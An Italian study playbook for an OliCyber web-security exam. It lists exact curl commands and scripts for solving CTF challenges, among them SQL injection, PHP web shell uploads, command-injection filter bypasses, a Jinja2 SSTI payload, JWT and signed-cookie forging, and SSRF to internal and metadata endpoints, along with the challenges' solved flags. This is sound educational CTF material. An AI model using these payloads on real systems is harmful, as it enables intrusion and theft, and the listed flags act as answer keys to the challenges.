# Parte 0 — Bootstrap d'esame (SSH, clone, tool)

## Bootstrap d’esame (fai questo per primo)

Scenario: le challenge girano in **container/VM headless**; tu lavori
dal **desktop Debian 13**. Internet è consentito, l’IA no. Obiettivo:
essere operativo in 2 minuti, con **il tool e questa guida** sulla
macchina. Se il tool non si può usare, la Parte I e la Parte II bastano
da sole (§0.5 spiega il metodo manuale).

### 0.1 Connetti via SSH

``` bash
# trova l'IP del target: dalla sua console  ip -4 a  /  hostname -I
# dal desktop, stessa rete:  nmap -sn 192.168.0.0/24
ssh utente@IP_TARGET            # o con chiave:  ssh -i ~/.ssh/esame utente@IP_TARGET
tmux                            # sessione persistente: un drop non uccide il lavoro (riattacco: tmux attach)
```

Se sulla target manca il server SSH:

``` bash
sudo apt install -y openssh-server && sudo systemctl enable --now ssh
```

Chiave senza password (una volta, dal desktop) e alias comodo:

``` bash
ssh-keygen -t ed25519 -f ~/.ssh/esame
ssh-copy-id -i ~/.ssh/esame.pub utente@IP_TARGET
printf 'Host esame\n  HostName IP_TARGET\n  User utente\n  IdentityFile ~/.ssh/esame\n' >> ~/.ssh/config
ssh esame
```

### 0.2 Clona il repo (il tool + i documenti)

Il repository è **pubblico**, quindi niente autenticazione:

``` bash
git clone https://github.com/MatteoTomassetti25/cysec_solver.git
cd cysec_solver
chmod +x solver
./solver            # TUI: 1) attacco WEB (inserisci URL)  2) HARDENING
```

Niente da installare: il tool è **Python 3 solo-stdlib**. Uso rapido non
interattivo:

``` bash
./solver http://<slug>.challs.olicyber.it/      # analizza e prova a risolvere da solo
./solver harden                                  # cheat-sheet hardening
```

Se la macchina target non ha Internet ma il desktop sì, portaci i file
via scp:

``` bash
scp -r ~/cysec_solver utente@IP_TARGET:~/
```

### 0.3 Snapshot SUBITO (prima di modificare, per l’hardening)

``` bash
# dall'hypervisor (scegli quello che hai):
VBoxManage snapshot "VM" take pre         # VirtualBox
virsh snapshot-create-as VM pre "pulito"  # KVM/libvirt
lxc snapshot C pre                         # LXD
# se sei solo DENTRO la macchina: versiona /etc con git
sudo apt install -y etckeeper && sudo etckeeper commit "stato iniziale"
```

### 0.4 Toolbox minimo (Internet consentito)

``` bash
# cosa c'e' / cosa manca
for t in curl python3 git nc jq; do command -v $t >/dev/null && echo "ok $t" || echo "MANCA $t"; done
# essenziali
sudo apt update && sudo apt install -y curl python3 git netcat-openbsd jq
# opzionali utili sul web
sudo apt install -y sqlmap ffuf exiftool binwalk
```

### 0.5 Se il tool non va: metodo manuale (copre tutta la Parte I)

Il tool automatizza, ma **questa guida basta da sola**. Imposta una
variabile con l’URL così i comandi sotto si copiano senza modifiche:

``` bash
export U=http://<slug>.challs.olicyber.it
```

Per OGNI challenge web parti sempre da questi **4 sguardi**, poi salta
alla sezione giusta della Parte I:

``` bash
# 1) SORGENTE (sblocca meta' delle challenge PHP)
curl -s "$U/?source"; curl -s "$U/?s"; curl -s "$U/index.phps"
# 2) HEADER (flag/indizi negli header, metodi ammessi)
curl -i "$U/"; curl -i -X OPTIONS "$U/"
# 3) COOKIE (ruolo / base64 / JSON manomettibile)
curl -i "$U/" | grep -i set-cookie
# 4) FILE NASCOSTI (backup, repo .git, robots)
curl -s "$U/robots.txt"; curl -s "$U/.git/HEAD"
```

Cosa hai visto → dove andare (Parte I):

| Indizio | Tipologia | Sezione |
|----|----|----|
| flag/indizio negli header, metodo strano | info nascosta | §1 |
| `Set-Cookie` con ruolo/numero/base64 | cookie/sessione | §2 |
| form di login, errore SQL | SQLi / type-juggle / NoSQL | §3 |
| campi `hidden` prezzo/ruolo | tampering | §4 |
| parametro = nome file | LFI / file disclosure | §5 |
| campo che finisce in shell / template | cmd injection / SSTI | §6 |
| form di upload | upload → RCE | §6b |
| `.git/HEAD` risponde | .git disclosure | §10b (Appendice A10) |
| token in URL / `/api/...` | IDOR / token prevedibile | §10 (A12) |
| cookie firmato `--<hmac>` / JWT | forging sessione | Appendice A3 |
| risposta più lenta coi char giusti | timing | §12 (A2) |

I casi che richiedono console, brute o più passi hanno la procedura
manuale completa nell’**Appendice A1–A15** in fondo alla Parte I.


# Parte I — Attacchi Web (OliCyber)

## Playbook CySec P1 — Attacchi Web & Hardening (passo-passo)

> Compagno del tool `./solver`. Per ogni tipologia: **come si
> riconosce**, **comandi esatti** per sfruttarla a mano, **esempio
> reale** (challenge del prof già risolta), **cosa fa il solver** in
> automatico. Tutto con la sola `curl`/stdlib: niente IA, come da
> regolamento d’esame.

------------------------------------------------------------------------

### 0. Metodo generale (sempre, prima di tutto)

Ricognizione in 60 secondi, poi si sceglie la tipologia:

``` bash
U=http://target.challs.olicyber.it/
curl -s -i "$U" | sed -n '1,20p'      # status, Server, Set-Cookie, header strani
curl -s "$U" | grep -ioE 'flag\{[^}]*\}'   # a volte la flag è già lì
curl -s "$U"                          # HTML: form, campi hidden, commenti
curl -s "$U" | grep -ioE '<form[^>]*>|name="[^"]+"|\.js|\.php'
curl -s "$U/robots.txt"               # path nascosti
for j in $(curl -s "$U" | grep -oE '[a-z0-9_]+\.js'); do curl -s "$U/$j"; done  # logica nel JS
```

Regola d’oro: **la flag si ottiene manomettendo un input che il server
si fida sia corretto** (cookie, campo hidden, parametro, header,
confronto di tipo). Trova quell’input.

`./solver "$U"` fa tutta questa catena da solo e si ferma alla prima
flag.

------------------------------------------------------------------------

### 1. Informazione nascosta nella risposta

**Riconoscimento:** pagina che sembra vuota/inutile, oppure testo che
dice “non puoi vederlo nel browser”. La flag è in un header HTTP, in un
commento, spezzata in più punti, o in un path non linkato.

**Exploit:**

``` bash
curl -s -i "$U" | grep -i flag          # flag in un response header
curl -s "$U" | grep -ioE 'flag\{[^}]*\}' # flag in un commento/testo nascosto
# flag spezzata in pezzi: raccogli tutti i frammenti e concatena nell'ordine
curl -s "$U" | grep -oE 'flag\{[^}]*|[a-z_]+\}'
```

**Esempi reali:** - **Headache** → `flag{s0no_1nc4strato_nell_h3ader}`
(dentro un header HTTP di risposta). - **Sito vuoto** → pezzi
`flag{you_` + `can_t_see_me_` + `in_the_browser}` sparsi nell’HTML =
`flag{you_can_t_see_me_in_the_browser}`. - **No robots here** →
`robots.txt` (o un path a caso) rivela una pagina nascosta → flag. -
**Rick roller** → la flag è a un endpoint non linkato (`/get_flag.php`).

**Solver:** legge header, commenti e `robots.txt`, segue i path citati,
e **ricompone da solo** la flag spezzata (`_assemble_flag`).

------------------------------------------------------------------------

### 2. Cookie / sessione manomessi

**Riconoscimento:** `Set-Cookie` presente; valore numerico, timestamp,
`admin=0`, o base64 di un JSON (carrello/sessione).

**Exploit:**

``` bash
curl -s -i "$U" | grep -i set-cookie            # vedi il cookie
# cookie numerico/contatore -> valore alto o 0
curl -s -b 'cookies=99999999' "$U"
# cookie di ruolo -> admin
curl -s -b 'session=admin' "$U"
# cookie = base64(JSON): decodifica, manometti, ri-codifica
echo 'eyJ...' | base64 -d                        # vedi il JSON
echo -n '{"user":"x","is_admin":1}' | base64     # rimetti is_admin=1, price=0...
curl -s -b 'session=<base64_manomesso>' "$U"
```

**Esempi reali:** - **Click Me** → `flag{n3v3r_tru5t_c00k1e5}` (cookie
contatore `cookies=99999999`). - **Cookie Monster Army** →
`flag{c00ki3_4rmy...}` (cookie → `admin`). - **A TOO small reminder** →
`flag{d0n7_cr3473_y0ur_535510n5}` (`session_id` IDOR: provi altri id
finché cadi su `/admin`).

**Solver:** `attack_time_cookie` (numerico→0 e →grande),
`attack_json_cookie` (decodifica base64/JSON, mette `is_admin=1`,
`price=0`, `role=admin`, ri-codifica).

------------------------------------------------------------------------

### 3. Bypass autenticazione (SQLi / confusione di tipo / NoSQL)

**Riconoscimento:** form di login username+password.

**Exploit:**

``` bash
# SQL injection classica (commenta il resto della query)
curl -s --data "username=admin'-- -&password=x" "$U/login.php"
curl -s --data "username=' OR '1'='1&password=' OR '1'='1" "$U/login.php"
# confusione di tipo PHP: password[]=x  -> strcmp(array,stringa) torna 0/NULL = "uguale"
curl -s --data "username=admin&password[]=x" "$U/login.php"
# NoSQL (Mongo): operatore $ne (diverso da niente = sempre vero)
curl -s --data "username[\$ne]=&password[\$ne]=" "$U/login.php"
# strcmp con 0e...: hash "magic" o confronto loose ==
```

**Esempi reali:** - **Basic SQLi** →
`flag{y0u_sh0uld_u53_pr3p4r3d_st4t3m3nt5}` (`username=admin'-- -`). -
**C style login** → `flag{strcmp_1s_n0t_s0_s4f3}` (confusione di tipo su
`strcmp`). - **Make a wish** → `flag{r3g3x_byp455_php_5tyl3}` (bypass
regex via array/type-juggle). - **SoundOfSilence** →
`flag{w0w_you_jus7_found_the_s0und_of_silenc3!}` (type-juggle).

**Solver:** `attack_sqli` (payload UNION/commento su user e pass),
`attack_type_juggle` (`campo[]` e `campo[$ne]` su tutti i form e param
GET).

**Magic hash (`==` con `0e...`):** se il sorgente confronta con `==` due
stringhe hash (`$x == substr(md5($x),0,N)`, o `md5($pw)=="0e..."`), PHP
tratta `0e<cifre>` come 0.0. Cerca un input `0e<cifre>` il cui hash
inizi con `0e`+sole cifre:

``` bash
python3 -c "import hashlib,itertools
for i in itertools.count():
 x='0e'+str(i); h=hashlib.md5(x.encode()).hexdigest()[:24]
 import re
 if re.match(r'0e\d{22}$',h): print(x); break"
```

**Esempio reale: ConfuseMe** → sorgente a `?s`:
`$input == substr(md5($input),0,24)`. Input `0e2977606` (md5 →
`0e8042...`, entrambi = 0) → `flag{0mg_php_c0mp4r150n_r34lly_5uck5}`.

**SQLi UNION con blacklist (bypass per annidamento):** se il server fa
`preg_replace('/UNION|SELECT|FROM|FLAG.../i','',$x)` UNA volta (non
ricorsivo), annida: `UNUNIONION`→`UNION`, `SELSELECTECT`→`SELECT`,
`FRFROMOM`→`FROM`, `flflagag`→`flag` (anche dentro i NOMI di
tabella/colonna, che il filtro mutila!). Dump schema:

``` bash
# email = x' UNUNIONION SELSELECTECT group_concat(table_name) FRFROMOM information_schema.tables-- -
# poi la tabella/colonna trovate, con FLAG annidato nei nomi
```

**Esempio reale: If you have no time (no-time)** → sorgente a
`database.php?show_source`, errori attivi. Tabella
`qua_trovi_la_tua_flag`, colonna `la_flag_sta_qua`:
`x' UNUNIONION SELSELECTECT la_flflagag_sta_qua FRFROMOM qua_trovi_la_tua_flflagag-- -`
→ `flag{1_d0n7_w4n7_70_w41t_ju57_61v3_m3_fl4g!}`.

------------------------------------------------------------------------

### 4. Logica applicativa / price tampering

**Riconoscimento:** shop/banca con campi `hidden` (`id`, `costo`,
`price`, `amount`), credito/saldo, carrello.

**Exploit:**

``` bash
curl -s "$U" | grep -ioE '<input[^>]*hidden[^>]*>'   # trova id/costo nascosti
# compra l'item costoso (quello della flag) con costo manomesso a 0
curl -s --data "id=2&costo=0" "$U/buy.php"
curl -s --data "id=2&costo=-1000" "$U/buy.php"       # prezzo negativo = ti accreditano
```

**Esempio reale:** - **Flags shop** → `flag{gr4zi3_p3r_l_4cqu1st0}`:
“Bandiera anonymous” (id=2, 1000€) comprata con `costo=0`. (Il prezzo è
un campo hidden → te lo fidi tu, non il server.)

**Solver:** `attack_tamper` manomette i campi hidden (prezzo→0, admin→1,
ruolo→admin, saldo→999999) e rinvia ogni form. (Tiene distinti i 3 “buy”
con id diversi.)

------------------------------------------------------------------------

### 5. LFI / file disclosure / download

**Riconoscimento:** parametro che sembra un nome file (`?page=`,
`?tema=`, `?file=`), pagina “download”.

**Exploit:**

``` bash
# path traversal diretto
curl -s "$U/?page=../../../../etc/passwd"
curl -s "$U/?file=/flag.txt"
# leggere il SORGENTE PHP (per trovare dove sta la flag / la logica)
curl -s "$U/?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d
# filtro "deve contenere .css/.php": accoda l'estensione o usa il wrapper con resource
curl -s "$U/?tema=../../../../flag.txt%00.css"       # null byte (PHP vecchi)
```

**Esempio reale:** - **Light or Dark?** →
`file_get_contents("static/css/".$tema)`, filtro “deve contenere
`.css`”, `..` permesso. Dove i wrapper `php://` sono attivi: leggi il
sorgente e poi il file flag. (Sull’istanza vista i wrapper erano spenti
→ via guidata nel tool.)

**Solver:** `attack_lfi` prova `php://filter`+decode e traversal a varie
profondità, ri-accoda l’estensione se il filtro lo richiede.

------------------------------------------------------------------------

### 6. Command injection / RCE

**Riconoscimento:** input che finisce in un comando di sistema (ping,
dns, “esegui”, terminale web). Spesso un endpoint scoperto nel JS
(`$.post('/handler.php',{cmd})`).

**Exploit:**

``` bash
# concatenazione comandi
curl -s --data "cmd=;cat /flag.txt" "$U/handler.php"
curl -s --data "cmd=|cat /flag.txt" "$U/handler.php"
curl -s --data 'cmd=$(cat /flag.txt)' "$U/handler.php"
# bypass filtri (challenge con blacklist):
#  - spazio vietato -> TAB (%09) o ${IFS}
curl -s --data "cmd=cat%09/flag.txt" "$U/handler.php"
#  - parola "flag" vietata -> quote-removal: fl'a'g (la shell toglie gli apici)
curl -s --data "cmd=cat%09/fl'a'g.txt" "$U/handler.php"
#  - output troncato a N char -> finestre con cut
curl -s --data "cmd=cut%09-c1-10%09/fl'a'g.txt" "$U/handler.php"
curl -s --data "cmd=cut%09-c11-20%09/fl'a'g.txt" "$U/handler.php"
# trovare il file: find / -iname fl'a'g.txt
```

**Esempio reale:** - **TIMP** →
`flag{1t's_4_l0ng_fl4g_but_s0me0n3_h4d_t0_re4d_1t!}`. Terminale web →
`POST /handler.php {cmd}` esegue shell (dash). Filtri: caratteri
speciali, la parola `flag` (ti risponde “Miao”), lo spazio, output a 10
char. Bypass: TAB, `fl'a'g`, `cut` a finestre, poi ricomponi.

**Solver:** `_js_endpoints` scopre `/handler.php` dal JS;
`attack_inject` prova i payload (incl. TAB e `fl'a'g`) sui campi
`cmd/host/ip/...`.

------------------------------------------------------------------------

### 6b. Upload di file → RCE (web shell)

**Riconoscimento:** form con `<input type=file>` (“carica
immagine/avatar/tartaruga”).

**Exploit:**

``` bash
echo '<?php system($_GET["c"]);?>' > s.php
curl -s -F "file=@s.php;type=image/png" "$U/index.php"   # cerca il path nella risposta!
# la risposta mostra dove è finito: /uploads/<hash>/s.php -> esegui
curl -s "$U/uploads/<hash>/s.php?c=cat+/flag*"
# se filtra l'estensione o vuole un'immagine vera: magic bytes GIF
printf 'GIF89a;\n<?php system($_GET["c"]);?>' > s.php   # tipo image/gif
```

**Esempio reale: Shells’ Revenge** → `flag{sh3l1_p0w3r_1s_k00p4_p0w3r}`.
Carichi `s.php`, la risposta rivela `/uploads/<md5>/s.php`, poi
`?c=cat /flag*` (gira come www-data).

**Doppia estensione (I got magic):** se il filtro vuole un’estensione
immagine, usa `s.php.png` (con magic bytes PNG `\x89PNG`): Apache col
legacy `AddHandler .php` esegue qualunque file con `.php` nel nome →
`flag{D0ubl3_ex7eN5i0nS_Ru1n3D_my_d4y!}`.

**Solver:** `attack_upload` carica una shell (plain, GIF89a/PNG-polyglot
e doppia estensione `.php.png/.gif/.jpg`), legge il path con `_UP_PATH`
ed esegue `cat /flag*`.

------------------------------------------------------------------------

### 7. SSTI (Server-Side Template Injection)

**Riconoscimento:** quello che scrivi viene “riflesso” e valutato (il
nome compare elaborato, non letterale).

**Exploit:**

``` bash
curl -s "$U/?name={{7*7}}"      # se risponde 49 -> template injection
curl -s "$U/?name={{7*8}}"      # conferma: 56
curl -s "$U/?name={{cycler.__init__.__globals__.os.popen('cat /flag*').read()}}"  # Jinja2
```

**Solver:** `attack_ssti` rileva l’engine con `{{7*7}}`→49 (verifica
`7*8`→56) e tenta la lettura di `/flag*`; se filtrato, stampa il punto
d’iniezione per l’exploit manuale.

------------------------------------------------------------------------

### 8. JWT

**Riconoscimento:** cookie/header `eyJ...` con due punti
(`header.payload.signature`).

**Exploit:**

``` bash
echo 'eyJ...' | cut -d. -f2 | base64 -d    # leggi il payload
# alg=none: header {"alg":"none"}, firma vuota, payload con admin=true
# alg confusion / chiave debole: rifirma HS256 con "secret"/chiave nota
```

**Solver:** `attack_jwt` prova `alg=none` e la rifirma HS256 con chiavi
deboli comuni, mettendo `admin/role` privilegiati.

------------------------------------------------------------------------

### 9. Crypto / logica lato client (JS)

**Riconoscimento:** il login/controllo avviene in un `.js` nel browser;
vedi chiavi, `AES_decrypt`, confronti di password nel sorgente JS.

**Exploit:** apri la console di Chrome (DevTools) e **esegui le funzioni
della pagina**:

``` javascript
// la pagina ha già la chiave e la funzione: fatti dare il valore
AES_decrypt('U2FsdGVkX1/...', 's3cr37key')   // = la password
```

`U2FsdGVkX1` = “Salted\_\_” → CryptoJS/OpenSSL. Da shell:

``` bash
echo 'U2FsdGVkX1/...' | openssl enc -aes-256-cbc -d -a -pass pass:LA_CHIAVE -md md5
```

**Esempio reale:** - **Just a reminder** → `default.js` ha
`s3cr37='ML4czctKUzigEeuR'` e `AES_decrypt('U2FsdGVkX1/...', s3cr37)`:
la password è la decifratura; il login corretto rivela la flag (codice
offuscato lato client). Tipologia da **console del browser**.

**Solver:** estrae chiavi/segreti dal JS (`_js_hits`) e indica la riga
da eseguire in console (passo guidato: queste richiedono un motore JS,
non sono auto headless).

------------------------------------------------------------------------

### 10. IDOR / privilege escalation / registrazione

**Riconoscimento:** risorse per id (`?id=`, `session_id`), oppure
registrazione utente + area admin.

**Exploit:**

``` bash
# IDOR: scorri gli id
for i in $(seq 0 50); do curl -s "$U/profile?id=$i" | grep -i flag; done
# register + privesc: crea utente, poi manometti ruolo/cookie per diventare admin
curl -s --data "username=x&password=x" "$U/register"
curl -s -b 'role=admin' "$U/admin"
```

**Esempi reali:** - **A TOO small reminder** (vedi §2, `session_id`
prevedibile → `/admin`). - **Admin’s secret** → registrazione +
escalation ad admin (cookie/sessione): tipologia register-then-privesc.

**Solver:** `attack_elevate`, `attack_login_flow` (anche registrazione),
`attack_json_api` (session_id prevedibile).

**IDOR su API REST:** se il JS fa `fetch('/api/note/'+id)`, scorri gli
id:

``` bash
for i in $(seq 0 20); do curl -s "$U/api/note/$i"; done   # la nota di userid 0 = admin
```

**Esempio: EasyNotes** → `/api/note/1` = nota di `userid:0` →
`flag{I_us3d_t0_st34l_c00k13s}`.

**Token prevedibile in URL (base64):** un redirect a
`change-password.php?token=Ym9i` (=base64 `bob`) → il token è solo
l’username. Rigenera per admin:

``` bash
echo -n admin | base64            # YWRtaW4=
curl -s "$U/change-password.php?token=YWRtaW4="   # salta il blocco sulla 1a pagina
```

**Esempio: Password changer 3000** → mostra la pw di admin =
`flag{0h_n0_y0u_c4n_m0d1fy_urls}`.

### 10b. .git esposto (source/secret disclosure)

**Riconoscimento:** server che serve l’intera cartella (Express
`static('.')`, Apache), flag “rimossa” dal repo. Il `.git` resta →
recuperi i file cancellati dalla history.

``` bash
curl -s "$U/.git/logs/HEAD"     # elenca i commit (hash)
git clone http://host/.git r    # se dumb-http attivo; altrimenti scarica gli oggetti:
# .git/objects/<2>/<38> sono zlib: inflate, leggi 'tree <hash>' e i blob (anche cancellati)
```

**Esempio: iForgot** → `express.static('.')`, flag.txt nel commit
iniziale → `flag{0h_r34lly_d1d_u_f0rg0t_t0_r3m0v3_th3_d0t_g1t_r3p0?!}`.
**Solver:** `attack_git` legge `logs/HEAD`, scarica gli oggetti (zlib) e
cerca la flag nei tree di ogni commit, file cancellati inclusi.

------------------------------------------------------------------------

### 11. Metodo HTTP / protocollo / “Simon says”

**Riconoscimento:** il server ti dice di fare una richiesta precisa
(metodo, header, body).

**Exploit:**

``` bash
curl -s -X OPTIONS "$U"            # metodi ammessi
curl -s -X FLAG "$U"               # metodo custom
curl -s -X POST -H 'X-Gabibbo: si' "$U"   # header/azione richiesti
```

**Esempio reale:** - **Gabibbo Says** (Express/Node) → “fai quello che
ti chiede il Gabibbo”: esegui la richiesta dettata
(metodo/header/sequenza). Tipologia protocollo/Simon-says.

**Solver:** `_try_methods` prova FLAG/OPTIONS/PUT/DEBUG/TRACE;
`attack_force_values` forza valori “dettati” dal sorgente.

------------------------------------------------------------------------

### 11b. Download lento / a catena (bypass della lentezza)

**Riconoscimento:** “download gratuito lento vs premium”. Il file è
servito a pezzi via JS.

**Exploit:** la lentezza è solo un `sleep` per richiesta → segui la
catena a piena velocità.

``` bash
# ogni blocco è JSON {"c":"pezzo","n":"token_successivo"}: parti da /download/flag/0
# e segui 'n' finché il testo si chiude, concatenando 'c'
```

**Esempio: FlagDownloader** → `/download/flag/<token>` a catena →
`flag{la_pazienza_e_la_virtu_dei_forti_3578735382}`.

### 11c. Cookie di sessione firmato (Rack/Flask/JWT)

**Riconoscimento:** cookie `rack.session`/`session` con `--<hmac>`
(Rack), o Flask `.`, o JWT. Contiene `is_admin=F`/`role`. Per elevare
serve la FIRMA.

``` bash
# se il secret è debole: bruta l'HMAC (flask-unsign, jwt_tool, o a mano) poi rifirma con is_admin=true
# Rack: base64(Marshal)--HMAC_SHA1(secret, base64); patcha F->T e rifirma
```

Nota: se il secret è random/forte (Sinatra default) non è forgiabile
headless (vedi ZioFrank).

### 12. Timing / random prevedibile

**Riconoscimento:** “time is key”, confronto password che esce prima
quando un char è giusto, token/seed basato sul tempo.

**Exploit:**

``` bash
# timing: misura la risposta char-per-char (chi è più lento ha il prefisso giusto)
for c in {a..z} {0..9}; do t=$( { time -p curl -s -o /dev/null --data "p=$c" "$U"; } 2>&1 | awk '/real/{print $2}'); echo "$c $t"; done
# seed temporale: la chiave dipende dall'ora del server (Date header) -> riproducila
curl -s -i "$U" | grep -i '^date'
```

**Esempi (tipologia):** Time is key, If you have no time,
TrulyRandomSignature.

**Solver:** `attack_timing` confronta i tempi char-by-char sul campo
sospetto.

------------------------------------------------------------------------

## HARDENING (sezione sistema del tool: `./solver harden`)

Per ogni area, i comandi che il tool stampa e salva in `solve.sh`:

- **permessi & SUID:** `find / -perm -4000 -type f 2>/dev/null` (SUID),
  `-2000` (SGID), `-0002` (world-writable); `chmod u-s/o-w <file>`.
- **utenti & password:** `awk -F: '($3==0){print $1}' /etc/passwd` (UID
  0 oltre root), `awk -F: '($2==""){print $1}' /etc/shadow` (senza
  password); `passwd -l`, `chage -M 90`.
- **SSH:** `PermitRootLogin no`, `PasswordAuthentication no`,
  `PermitEmptyPasswords no`, poi `systemctl restart ssh`.
- **firewall:** policy `DROP` di default, poi permetti `lo`,
  `ESTABLISHED,RELATED`, e `22`.
- **servizi & porte:** `ss -tulpn`,
  `systemctl list-unit-files --state=enabled`,
  `systemctl disable --now <servizio>`.
- **kernel/sysctl:** ASLR `kernel.randomize_va_space=2`,
  `tcp_syncookies=1`, `rp_filter=1`, `accept_redirects=0`,
  `ip_forward=0` (poi `sysctl -p`).
- **log & audit, sudo (visudo), aggiornamenti, cron, PAM/login.defs,
  fstab, fail2ban, core dump, banner, tempo:** stessa logica — il tool
  elenca il comando e cosa fa.

Metodo hardening: *enumera lo stato attuale → correggi al minimo
necessario → verifica.*

------------------------------------------------------------------------

## Tabella di categorizzazione (challenge del prof)

| \# Categoria | Challenge | Stato |
|----|----|----|
| 1 Info nascosta | Headache, Sito vuoto, No robots here, Rick roller | ✅ auto |
| 2 Cookie/sessione | Click Me, Cookie Monster Army, A TOO small reminder | ✅ auto |
| 3 Auth bypass (SQLi/type) | Basic SQLi, C style login, Make a wish, SoundOfSilence | ✅ auto |
| 3 Magic hash (==) | ConfuseMe | ✅ (brute `0e`) |
| 4 Price tampering | Flags shop | ✅ auto |
| 4 Price/logica | MEME SHOP | ✅ auto |
| 10 IDOR API | EasyNotes (/api/note/1) | ✅ manuale |
| 10 Token base64 | Password changer 3000 | ✅ manuale |
| 10b .git disclosure | iForgot | ✅ auto (attack_git) |
| 9 Crypto JS client | Just a reminder (AES CryptoJS) | ✅ (openssl+console) |
| 6b Upload doppia-ext | I got magic | ✅ auto |
| 10 IDOR/privesc | Admin’s secret | 🔶 login senza cookie, da capire |
| 11b Download a catena | FlagDownloader 1 | ✅ manuale |
| 11 Protocollo | Gabibbo Says (POST gabibbo=angry) | ✅ manuale |
| 11c Cookie firmato | ZioFrank (Rack is_admin) | 🔶 secret non brute |
| 5 LFI/file | Light or Dark? | 🔶 guidato |
| 6 Command injection | TIMP, ZioFrank, Sn4ck, Curious George | 🔶 TIMP risolta; altre guidate |
| 6b Upload → RCE | Shells’ Revenge | ✅ auto |
| 6b Upload (dietro login) | Shells’ Revenge 2 | 🔶 login prima |
| 11 Protocollo/metodo | Gabibbo Says | 🔶 guidato |
| 3 SQLi UNION+blacklist | If you have no time (no-time) | ✅ (annidamento) |
| 12 Timing | Time is key (usleep char-by-char) | 🔶 attack_timing (lento) |
| 12 Random/firma | TrulyRandomSignature | 🔶 guidato |
| 4 Banca/logica | virtualBank, NFT gallery | 🔶 guidato (multi-step) |
| misc | EasyNotes, Pincode, FrittoMisto 1, Flag Pass, Password changer 3000, ConfuseMe, iForgot | 🔶 da investigare |

✅ = il solver la risolve da solo. 🔶 = passo guidato (il tool esegue le
prove dal vivo e mostra la ricetta esatta) o va fatta in
console/multi-step.

------------------------------------------------------------------------

## APPENDICE — Procedure manuali (quando l’automatico non basta)

Casi che il solver NON risolve da solo (serve console del browser, un
calcolo offline, una wordlist, più passi a stato, o un target interno).
Per ognuno: **quando** riconoscerlo e la **procedura passo-passo**
esatta.

### A1. Trovare il sorgente (sblocca quasi tutto)

Metà delle challenge PHP espone il sorgente: leggilo PRIMA di tentare a
caso.

``` bash
for q in "?s" "?source" "?show_source" "?source=1" "index.phps" "index.php~" \
         "index.php.bak" ".index.php.swp" "/.git/" "/app.py" "/server.js"; do
  echo "== $q =="; curl -s "$U/$q" | head -c 300
done
```

Se vedi `highlight_file`/`show_source` nel sorgente, c’è un parametro
apposito. Nel sorgente cerca: `==` (magic hash), `strcmp`/`$_GET[...][]`
(type juggle), `system/exec/shell_exec` (cmdi),
`include/file_get_contents` (LFI), `preg_replace` con blacklist (SQLi
bypass).

### A2. Timing attack (Time is key)

**Quando:** il sorgente confronta char-per-char con un `sleep`/`usleep`
dopo ogni carattere giusto (il tempo di risposta cresce col numero di
caratteri corretti).

**Procedura:** 1. Fissa l’alfabeto probabile (`flag{...}` → parti da
`flag{`, poi `a-z0-9_}`). 2. Per ogni posizione, prova ogni carattere e
**misura il tempo**: quello più lento è giusto.

``` bash
U=http://time-is-key.challs.olicyber.it/
known="flag{"
for pos in $(seq 1 30); do
  best=""; bestt=0
  for c in {a..z} {0..9} _ ! "}"; do
    cand="$known$c"
    t=$( { /usr/bin/time -p curl -s -o /dev/null --data-urlencode "flag=$cand" "$U"; } 2>&1 | awk '/real/{print $2}')
    awk "BEGIN{exit !($t>$bestt)}" && { bestt=$t; best=$c; }
  done
  known="$known$best"; echo "$known  (${bestt}s)"
  [ "$best" = "}" ] && break
done
```

3.  Ripeti finché compare `}`. (Lento: ~1s per carattere giusto. Riduci
    l’alfabeto se conosci il formato.)

### A3. Forgiare un cookie di sessione firmato (ZioFrank — Rack)

**Quando:** cookie `rack.session=<base64>--<hmac>` (Ruby), `session=...`
Flask, o un JWT, con dentro `is_admin`/`role`. Per elevarti devi
RIFIRMARE col secret.

**Procedura (Rack, HMAC-SHA1):** 1. Registrati/loggati e cattura il
cookie: `base64_data--firma`. 2. **Bruta il secret** (serve una wordlist
tipo rockyou; `/usr/share/dict/words` basta se è una parola comune):

``` python
import hmac, hashlib
data, sig = cookie.split("--")
for s in open("rockyou.txt", errors="ignore"):
    s=s.strip()
    if hmac.new(s.encode(), data.encode(), hashlib.sha1).hexdigest()==sig:
        print("SECRET:", s); break
```

3.  **Patcha** il Marshal (`is_admin` false=byte `F` 0x46 → true=`T`
    0x54), **rifirma** e rimanda:

``` python
import base64, urllib.parse
raw=base64.b64decode(data); j=raw.find(b"F", raw.find(b"is_admin"))
new=base64.b64encode(raw[:j]+b"T"+raw[j+1:]).decode()
nsig=hmac.new(secret.encode(), new.encode(), hashlib.sha1).hexdigest()
cookie="rack.session="+urllib.parse.quote(new)+"--"+nsig
# curl -b "$cookie" http://host/
```

- **Flask** (`session=...`): usa
  `flask-unsign --unsign --wordlist rockyou.txt` poi
  `flask-unsign --sign --cookie "{...,'admin':True}" --secret <trovato>`.
- **JWT**: `alg=none` (firma vuota) o `jwt_tool -C -d rockyou.txt` per
  HS256 a secret debole.
- Se il secret è random/forte (Sinatra default) → non forgiabile
  headless.

### A4. SSRF + Proof of Work (virtualBank — /jobs)

**Quando:** una pagina ti chiede di inviare un URL che il server poi
FETCHA (“lascia il tuo CV”), spesso con una PoW da risolvere prima.

**Procedura:** 1. Risolvi la PoW (di solito: trova X tale che
`sha256(prefix+X)` inizi con N zeri / col valore dato). Script:

``` python
import hashlib, itertools
pref="ae0ba"   # il valore richiesto dalla pagina
for i in itertools.count():
    if hashlib.sha256((pref+str(i)).encode()).hexdigest().startswith("0000"): print(i); break
```

2.  Nel campo URL metti un target INTERNO e leggi la risposta riflessa:
    `http://127.0.0.1/`, `http://localhost:<porta>/admin`,
    `http://127.0.0.1/flag`, `file:///flag`, `http://169.254.169.254/`
    (metadata).
3.  Scorri le porte/percorsi interni finché la risposta contiene la
    flag.

### A5. Crypto lato client / console del browser (Just a reminder)

**Quando:** login/controllo fatto in un `.js` (vedi chiavi,
`AES_decrypt`, confronti password).

**Procedura:** 1. Apri la pagina, F12 → Console. Chiama direttamente le
funzioni della pagina:

``` javascript
AES_decrypt('U2FsdGVkX1/...', 's3cr37key')     // = la password/segreto
```

2.  Da shell (CryptoJS = OpenSSL “Salted\_\_“, KDF MD5):

``` bash
echo 'U2FsdGVkX1/...' | openssl enc -aes-256-cbc -d -a -pass pass:LA_CHIAVE -md md5
```

3.  Inserisci il valore nel form e **lascia girare il JS** (la flag
    spesso esce via `alert`):

``` javascript
window.alert = m => console.log(m);   // cattura l'alert
username.value='admin'; password.value='<pw>'; login_check();
```

### A6. Magic hash `==` (ConfuseMe) — brute offline

